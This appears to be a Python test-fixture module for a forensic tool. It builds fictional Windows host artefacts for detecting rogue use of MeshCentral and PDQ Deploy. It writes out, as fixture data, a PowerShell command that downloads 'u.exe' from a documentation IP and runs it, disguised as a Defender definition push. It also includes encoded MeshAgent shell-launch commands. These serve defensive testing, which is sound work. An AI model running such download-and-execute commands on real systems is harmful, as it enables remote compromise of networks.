"""Fictional hosts for MeshCentral and PDQ Deploy (built from public sources, not lab-tested). Every value is invented:
documentation IPs (RFC 5737), private LAN ranges, .test domains, made-up accounts and SIDs.

MESH-WS05  a MeshCentral agent installed by lab.user from C:\\Users\\Public, answering to the operator's own server.
           Event shapes follow lab round 11 (agent 2026-Feb-15): TaskScheduler 106 (UserContext = the machine
           account that registered the task) comes just BEFORE 4698; svchost runs 'MeshAgent.exe -b64exec
           <win-dispatcher>' which starts conhost and the shell; the agent polls idle time every 5 minutes with
           another -b64exec (win-deskutils). The agent's binary was also copied under another name (Amcache).
  04:30:00  C:\\Users\\Public\\meshagent64.exe -fullinstall (parent explorer.exe, user lab.user)
  04:30:02  7045 'Mesh Agent' -> MeshAgent.exe --installedByUser="<lab.user's SID>"; firewall rule (inbound UDP)
  04:35:00  idle-time poll (background, not a shell)
  04:40:00  Admin Shell: 106, 4698 (S-1-5-18), 4699; cmd.exe (SYSTEM label) -> whoami, hostname
  04:42:00  User Shell: 106, 4698 (lab.user's SID), 4699; powershell.exe -> net user

PDQ-CON01  a PDQ Deploy console (installed long before). Database.db holds two deployments; times are the console's
           local time (UTC-7, from the audit log's Created offset):
  2026-04-20 10:00 local  CORP\\it.admin  'Chrome_Update_117' -> 3 workstations (routine)
  2026-05-05 21:58 local  CORP\\svc.deploy  'Defender_Definition_Push' -> 12 hosts in 20 minutes; the package
                          downloads and runs a binary (audit log)
PDQ-SRV02  one of the 12 targets: 5140 ADMIN$ and 4624 type 3 from the console 10.0.20.15, 7045
           PDQDeployRunner-1 (account CORP\\svc.deploy), 7036 running / stopped, and the runner's process tree
           (UTC 2026-05-06 04:58:30 to 04:59:10).
"""

from __future__ import annotations

import os
import sqlite3
from datetime import datetime, timedelta, timezone
from pathlib import Path

from .hive_writer import Key, utc, write_empty_evtx, write_hive
from .virtual_files import record, write_or_record

# ----------------------------------------------------------------------------------------------- MeshCentral
MESH_HOST, MESH_USER = "MESH-WS05", "lab.user"
MESH_SID = "S-1-5-21-1111111111-2222222222-3333333333-1001"
MESH_SERVER = "mesh.example-ops.test"
MESH_DIR = "C:\\Program Files\\Mesh Agent"
FW_RULE = ("v2.30|Action=Allow|Active=TRUE|Dir=In|Protocol=17|Profile=Domain|Profile=Private|Profile=Public|"
           f"App={MESH_DIR}\\MeshAgent.exe|Name=Mesh Agent WebRTC Traffic|Desc=Mesh Central Agent WebRTC P2P Traffic|"
           "Edge=TRUE|")
MSH = (f"MeshName=IT Support\r\nMeshType=2\r\nMeshID=0x{'AB' * 24}\r\nServerID={'CD' * 24}\r\n"
       f"MeshServer=wss://{MESH_SERVER}:443/agent.ashx\r\n").encode()


def _ev(n, ts, provider, eid, channel, data):
    from roguermm.model import EventRecord, SourceRef
    log = {"Security": "Security", "System": "System",
           "Microsoft-Windows-TaskScheduler/Operational": "Microsoft-Windows-TaskScheduler%4Operational"}[channel]
    return EventRecord(channel=channel, provider=provider, event_id=eid,
                       ts=datetime.fromisoformat(ts).replace(tzinfo=timezone.utc), computer="x", record_id=n,
                       source=SourceRef(f"C\\Windows\\System32\\winevt\\Logs\\{log}.evtx", f"record {n}"), data=data)


def _p(n, ts, exe, cmd, parent, pid, ppid, user):
    return _ev(n, ts, "Microsoft-Windows-Security-Auditing", 4688, "Security",
               {"NewProcessName": exe, "CommandLine": cmd, "ParentProcessName": parent, "NewProcessId": pid,
                "ProcessId": ppid, "SubjectUserName": user})


def _task_xml(user_id: str, port: str) -> str:
    return ("<?xml version=\"1.0\" encoding=\"UTF-16\"?><Task><Triggers><TimeTrigger><StartBoundary>"
            "2021-01-01T00:00</StartBoundary></TimeTrigger></Triggers><Principals><Principal id=\"Author\">"
            f"<UserId>{user_id}</UserId><RunLevel>LeastPrivilege</RunLevel></Principal></Principals><Actions>"
            f"<Exec><Command>{MESH_DIR}\\MeshAgent.exe</Command><Arguments>{_b64(_shell_js(port))}</Arguments>"
            "</Exec></Actions></Task>")


def _shell_js(port: str) -> str:
    return f"require('win-console').hide();require('win-dispatcher').connect('{port}');"


IDLE_JS = "var x;try{x=require('win-deskutils').dispatch('idle', 'getSeconds', []);}catch(z){}process.exit(0);"


def _b64(js: str) -> str:
    import base64
    return "-b64exec " + base64.b64encode(js.encode()).decode()


def _label(e, label):
    e.data["MandatoryLabel"] = label
    return e


def mesh_events() -> list:
    agent = f"{MESH_DIR}\\MeshAgent.exe"
    sec = "Microsoft-Windows-Security-Auditing"
    ts_ = "Microsoft-Windows-TaskScheduler"
    tsch = "Microsoft-Windows-TaskScheduler/Operational"
    cmd, ps = "C:\\Windows\\System32\\cmd.exe", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
    host = "C:\\Windows\\system32\\conhost.exe"
    sysl, medl = "S-1-16-16384", "S-1-16-8192"
    return [
        _p(901, "2026-05-06T04:30:00", "C:\\Users\\Public\\meshagent64.exe",
           "C:\\Users\\Public\\meshagent64.exe -fullinstall", "C:\\Windows\\explorer.exe", "0x500", "0x400", MESH_USER),
        _ev(902, "2026-05-06T04:30:02", "Service Control Manager", 7045, "System",
            {"ServiceName": "Mesh Agent", "ImagePath": f'"{agent}"', "AccountName": "LocalSystem"}),
        _p(903, "2026-05-06T04:30:03", agent, f'"{agent}" --installedByUser="{MESH_SID}"',
           "C:\\Windows\\System32\\services.exe", "0x600", "0x2a0", "MESH-WS05$"),
        # idle-time poll: background, never a shell
        _p(904, "2026-05-06T04:35:00", agent, f"MeshAgent.exe {_b64(IDLE_JS)}", agent, "0x650", "0x600", "MESH-WS05$"),
        _p(905, "2026-05-06T04:35:00.004", host, f"\\??\\{host} 0xffffffff -ForceV1", agent, "0x651", "0x650",
           "MESH-WS05$"),
        # Admin Shell
        _ev(910, "2026-05-06T04:40:00", ts_, 106, tsch, {"TaskName": "\\MeshUserTask",
                                                         "UserContext": "WORKGROUP\\MESH-WS05$"}),
        _ev(911, "2026-05-06T04:40:00.0002", sec, 4698, "Security",
            {"TaskName": "\\MeshUserTask", "TaskContent": _task_xml("S-1-5-18", "2735"),
             "SubjectUserName": "MESH-WS05$"}),
        _p(912, "2026-05-06T04:40:00.008", agent, f'"{agent}" {_b64(_shell_js("2735"))}',
           "C:\\Windows\\System32\\svchost.exe", "0x700", "0x640", "MESH-WS05$"),
        _ev(913, "2026-05-06T04:40:00.015", sec, 4699, "Security", {"TaskName": "\\MeshUserTask"}),
        _p(914, "2026-05-06T04:40:00.160", host, f"\\\\?\\{host} --headless --width 235", agent, "0x701", "0x700",
           "MESH-WS05$"),
        _label(_p(915, "2026-05-06T04:40:00.170", cmd, cmd, agent, "0x710", "0x700", "MESH-WS05$"), sysl),
        _p(916, "2026-05-06T04:40:07", "C:\\Windows\\System32\\whoami.exe", "whoami", cmd, "0x711", "0x710",
           "MESH-WS05$"),
        _p(917, "2026-05-06T04:40:09", "C:\\Windows\\System32\\HOSTNAME.EXE", "hostname", cmd, "0x712", "0x710",
           "MESH-WS05$"),
        # User Shell
        _ev(920, "2026-05-06T04:42:00", ts_, 106, tsch, {"TaskName": "\\MeshUserTask",
                                                         "UserContext": "WORKGROUP\\MESH-WS05$"}),
        _ev(921, "2026-05-06T04:42:00.0002", sec, 4698, "Security",
            {"TaskName": "\\MeshUserTask", "TaskContent": _task_xml(MESH_SID, "4657"),
             "SubjectUserName": "MESH-WS05$"}),
        _p(922, "2026-05-06T04:42:00.008", agent, f'"{agent}" {_b64(_shell_js("4657"))}',
           "C:\\Windows\\System32\\svchost.exe", "0x800", "0x640", "MESH-WS05$"),
        _ev(923, "2026-05-06T04:42:00.015", sec, 4699, "Security", {"TaskName": "\\MeshUserTask"}),
        _label(_p(924, "2026-05-06T04:42:00.170", ps, ps, agent, "0x810", "0x800", MESH_USER), medl),
        _p(925, "2026-05-06T04:42:05", "C:\\Windows\\System32\\net.exe", "net user", ps, "0x811", "0x810", MESH_USER),
        # not the operator: a later cmd.exe the user opened from Explorer
        _p(930, "2026-05-06T04:50:00", cmd, "cmd.exe /c ver", "C:\\Windows\\explorer.exe", "0x900", "0x400",
           MESH_USER),
    ]


def mesh_amcache() -> list:
    from roguermm.model import AmcacheEntry, SourceRef
    return [AmcacheEntry(path="c:\\programdata\\svcupdate\\svcupdate.exe", name="svcupdate.exe", original_name=None,
                         product="MeshCentral Background Service Agent", publisher=None, version="1.1.0",
                         sha1="1" * 40, size=3_500_000, link_date=None,
                         last_write=utc("2026-05-06T04:50:00Z"),
                         source=SourceRef("C\\Windows\\AppCompat\\Programs\\Amcache.hve", "entry 5"))]


def build_mesh_host(dest: Path) -> Path:
    sysroot = Path(dest) / "C"
    cfg = sysroot / "Windows" / "System32" / "config"
    when = utc("2026-05-06T05:00:00Z")
    system = Key("ROOT", when)
    system.key("Select").dword("Current", 1)
    cs = system.key("ControlSet001")
    cs.key("Control\\ComputerName\\ComputerName").sz("ComputerName", MESH_HOST)
    cs.key("Services\\Mesh Agent", utc("2026-05-06T04:30:02Z")) \
        .sz("ImagePath", f'"{MESH_DIR}\\MeshAgent.exe" --installedByUser="{MESH_SID}"') \
        .sz("DisplayName", "Mesh Agent").dword("Start", 2).dword("Type", 0x10).sz("ObjectName", "LocalSystem")
    cs.key("Services\\SharedAccess\\Parameters\\FirewallPolicy\\FirewallRules") \
        .sz("{00000000-0000-4000-8000-00000000fe01}", FW_RULE) \
        .sz("{00000000-0000-4000-8000-00000000fe02}", "v2.30|Action=Allow|Active=TRUE|Dir=In|Protocol=6|LPort=3389|"
                                                       "App=%SystemRoot%\\system32\\svchost.exe|Name=Remote Desktop|")
    write_hive(system, cfg / "SYSTEM", "SYSTEM", when)
    soft = Key("ROOT", when)
    soft.key("Microsoft\\Windows NT\\CurrentVersion").sz("ProductName", "Windows 10 Enterprise").sz("CurrentBuild",
                                                                                                    "19045")
    soft.key(f"Microsoft\\Windows NT\\CurrentVersion\\ProfileList\\{MESH_SID}") \
        .sz("ProfileImagePath", f"C:\\Users\\{MESH_USER}", expand=True)
    soft.key("Open Source\\Mesh Agent", utc("2026-05-06T04:30:03Z")) \
        .sz("MeshServerUrl", f"wss://{MESH_SERVER}:443/agent.ashx").sz("NodeId", "fakeNodeIdForTests0000")
    write_hive(soft, cfg / "SOFTWARE", "SOFTWARE", when)
    write_empty_evtx(sysroot / "Windows" / "System32" / "winevt" / "Logs" / "System.evtx")
    write_or_record(sysroot, "Program Files\\Mesh Agent\\MeshAgent.msh", MSH, utc("2026-05-06T04:30:02Z"))
    record(sysroot, "Program Files\\Mesh Agent\\MeshAgent.exe", utc("2026-05-06T04:30:02Z"), 3_500_000)
    return sysroot


# ----------------------------------------------------------------------------------------------- PDQ Deploy
CONSOLE, CONSOLE_IP, TARGET = "PDQ-CON01", "10.0.20.15", "PDQ-SRV02"
PAYLOAD_URL = "http://203.0.113.50/u.exe"
BAD_CMD = f"powershell.exe -NoProfile -Command \"iwr {PAYLOAD_URL} -OutFile C:\\Windows\\Temp\\u.exe; " \
          "C:\\Windows\\Temp\\u.exe\""
EVIL_TARGETS = [TARGET] + [f"WS-{n:02d}" for n in range(1, 12)]
PDQ_DIR = "ProgramData\\Admin Arsenal\\PDQ Deploy"
AUDIT = ("2026-04-20 09:55:00-07:00 Created package 'Chrome_Update_117'; Command: msiexec /i "
         "\\\\fs01\\pkg\\GoogleChrome.msi /qn\r\n"
         "2026-04-20 10:00:00-07:00 Deployment started: 'Chrome_Update_117' by CORP\\it.admin\r\n"
         f"2026-05-05 21:55:10-07:00 Created package 'Defender_Definition_Push'; PowerShell: {BAD_CMD}\r\n"
         "2026-05-05 21:58:00-07:00 Deployment started: 'Defender_Definition_Push' by CORP\\svc.deploy\r\n").encode()
SUMMARY = (b"PDQ Deploy console summary\r\nVersion: 19.4.0.0\r\nBackground Service User: CORP\\svc.deploy\r\n"
           b"Run As: Deploy User\r\nLicense Email: pdq-admin@proton.me\r\n")


def _database(path: Path) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    con = sqlite3.connect(path)
    con.execute("CREATE TABLE Deployments (DeploymentId INTEGER PRIMARY KEY, PackageName TEXT, "
                "DeployConsoleUser TEXT, DeployConsole TEXT, Started TEXT, Finished TEXT)")
    con.execute("CREATE TABLE DeploymentComputers (DeploymentComputerId INTEGER PRIMARY KEY, DeploymentId INTEGER, "
                "ShortName TEXT, Status TEXT)")
    con.execute("INSERT INTO Deployments VALUES (1, 'Chrome_Update_117', 'CORP\\it.admin', 'PDQ-CON01', "
                "'2026-04-20 10:00:00', '2026-04-20 10:04:00')")
    con.execute("INSERT INTO Deployments VALUES (2, 'Defender_Definition_Push', 'CORP\\svc.deploy', 'PDQ-CON01', "
                "'2026-05-05 21:58:00.1234567', '2026-05-05 22:18:00')")
    rows = [(1, n, "Successful") for n in ("WS-31", "WS-32", "WS-33")] + [(2, n, "Successful") for n in EVIL_TARGETS]
    con.executemany("INSERT INTO DeploymentComputers (DeploymentId, ShortName, Status) VALUES (?, ?, ?)", rows)
    con.commit()
    con.close()


def build_pdq_console(dest: Path) -> Path:
    sysroot = Path(dest) / "C"
    cfg = sysroot / "Windows" / "System32" / "config"
    when = utc("2026-05-06T06:00:00Z")
    system = Key("ROOT", when)
    system.key("Select").dword("Current", 1)
    cs = system.key("ControlSet001")
    cs.key("Control\\ComputerName\\ComputerName").sz("ComputerName", CONSOLE)
    cs.key("Control\\TimeZoneInformation").sz("TimeZoneKeyName", "Pacific Standard Time") \
        .dword("ActiveTimeBias", 420)
    exe = "C:\\Program Files (x86)\\Admin Arsenal\\PDQ Deploy\\PDQDeployService.exe"
    cs.key("Services\\PDQDeploy", utc("2025-11-01T16:00:00Z")).sz("ImagePath", f'"{exe}" service') \
        .sz("DisplayName", "PDQ Deploy").dword("Start", 2).dword("Type", 0x10).sz("ObjectName", "CORP\\svc.deploy")
    write_hive(system, cfg / "SYSTEM", "SYSTEM", when)
    soft = Key("ROOT", when)
    soft.key("Microsoft\\Windows NT\\CurrentVersion").sz("ProductName", "Windows 10 Enterprise").sz("CurrentBuild",
                                                                                                    "19045")
    write_hive(soft, cfg / "SOFTWARE", "SOFTWARE", when)
    write_empty_evtx(sysroot / "Windows" / "System32" / "winevt" / "Logs" / "System.evtx")
    write_or_record(sysroot, f"{PDQ_DIR}\\PDQDeployAuditLog.log", AUDIT, utc("2026-05-06T04:58:00Z"))
    write_or_record(sysroot, f"{PDQ_DIR}\\console_summary.txt", SUMMARY, utc("2025-11-01T16:00:00Z"))
    db = sysroot / Path(PDQ_DIR.replace("\\", "/")) / "Database.db"
    _database(db)
    stamp = utc("2026-05-06T05:18:00Z").timestamp()             # the last write: the second push finished
    os.utime(db, (stamp, stamp))
    record(sysroot, "Program Files (x86)\\Admin Arsenal\\PDQ Deploy\\PDQDeployService.exe",
           utc("2025-10-01T12:00:00Z"), 9_000_000)
    record(sysroot, "Program Files (x86)\\Admin Arsenal\\PDQ Deploy\\PDQDeployConsole.exe",
           utc("2025-10-01T12:00:00Z"), 12_000_000)
    return sysroot


T0 = datetime(2026, 5, 6, 4, 58, 30, tzinfo=timezone.utc)      # 21:58:30 at the console (UTC-7)


def target_events() -> list:
    sec = "Microsoft-Windows-Security-Auditing"
    runner = "C:\\Windows\\AdminArsenal\\PDQDeployRunner\\service-1\\PDQDeployRunner-1.exe"
    ps = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
    cmd = "C:\\Windows\\System32\\cmd.exe"

    def at(sec_):
        return (T0 + timedelta(seconds=sec_)).replace(tzinfo=None).isoformat()
    return [
        _ev(950, at(-1.2), sec, 4624, "Security", {"LogonType": "3", "IpAddress": CONSOLE_IP,
                                                    "TargetUserName": "svc.deploy", "WorkstationName": CONSOLE}),
        _ev(951, at(-1.0), sec, 5140, "Security", {"ShareName": "\\\\*\\ADMIN$", "IpAddress": CONSOLE_IP,
                                                    "SubjectUserName": "svc.deploy"}),
        _ev(952, at(0), "Service Control Manager", 7045, "System",
            {"ServiceName": "PDQDeployRunner-1", "AccountName": "CORP\\svc.deploy",
             "ImagePath": "%windir%\\AdminArsenal\\PDQDeployRunner\\service-1\\PDQDeployRunner-1.exe"}),
        _ev(953, at(0.2), "Service Control Manager", 7036, "System", {"param1": "PDQDeployRunner-1",
                                                                      "param2": "running"}),
        _p(954, at(0.3), runner, runner, "C:\\Windows\\System32\\services.exe", "0x2000", "0x2a0", "svc.deploy"),
        _p(955, at(1), cmd, f'cmd.exe /c "C:\\Windows\\AdminArsenal\\PDQDeployRunner\\service-1\\exec\\script.cmd"',
           runner, "0x2100", "0x2000", "svc.deploy"),
        _p(956, at(1.1), "C:\\Windows\\System32\\conhost.exe", "conhost.exe 0xffffffff -ForceV1", cmd, "0x2110",
           "0x2100", "svc.deploy"),
        _p(957, at(2), ps, "powershell.exe -NonInteractive -ExecutionPolicy Bypass -File "
                           "C:\\Windows\\AdminArsenal\\PDQDeployRunner\\service-1\\exec\\user.ps1",
           cmd, "0x2200", "0x2100", "svc.deploy"),
        _p(958, at(3), ps, BAD_CMD, ps, "0x2300", "0x2200", "svc.deploy"),
        _p(959, at(9), "C:\\Windows\\Temp\\u.exe", "C:\\Windows\\Temp\\u.exe", ps, "0x2400", "0x2300", "svc.deploy"),
        _ev(960, at(40), "Service Control Manager", 7036, "System", {"param1": "PDQDeployRunner-1",
                                                                     "param2": "stopped"}),
        _p(961, at(300), cmd, "cmd.exe /c ipconfig", "C:\\Windows\\explorer.exe", "0x3000", "0x400", "someone"),
    ]


def build_pdq_target(dest: Path) -> Path:
    sysroot = Path(dest) / "C"
    cfg = sysroot / "Windows" / "System32" / "config"
    when = utc("2026-05-06T06:00:00Z")
    system = Key("ROOT", when)
    system.key("Select").dword("Current", 1)
    system.key("ControlSet001\\Control\\ComputerName\\ComputerName").sz("ComputerName", TARGET)
    write_hive(system, cfg / "SYSTEM", "SYSTEM", when)
    soft = Key("ROOT", when)
    soft.key("Microsoft\\Windows NT\\CurrentVersion").sz("ProductName", "Windows Server 2022").sz("CurrentBuild",
                                                                                                  "20348")
    write_hive(soft, cfg / "SOFTWARE", "SOFTWARE", when)
    write_empty_evtx(sysroot / "Windows" / "System32" / "winevt" / "Logs" / "System.evtx")
    return sysroot
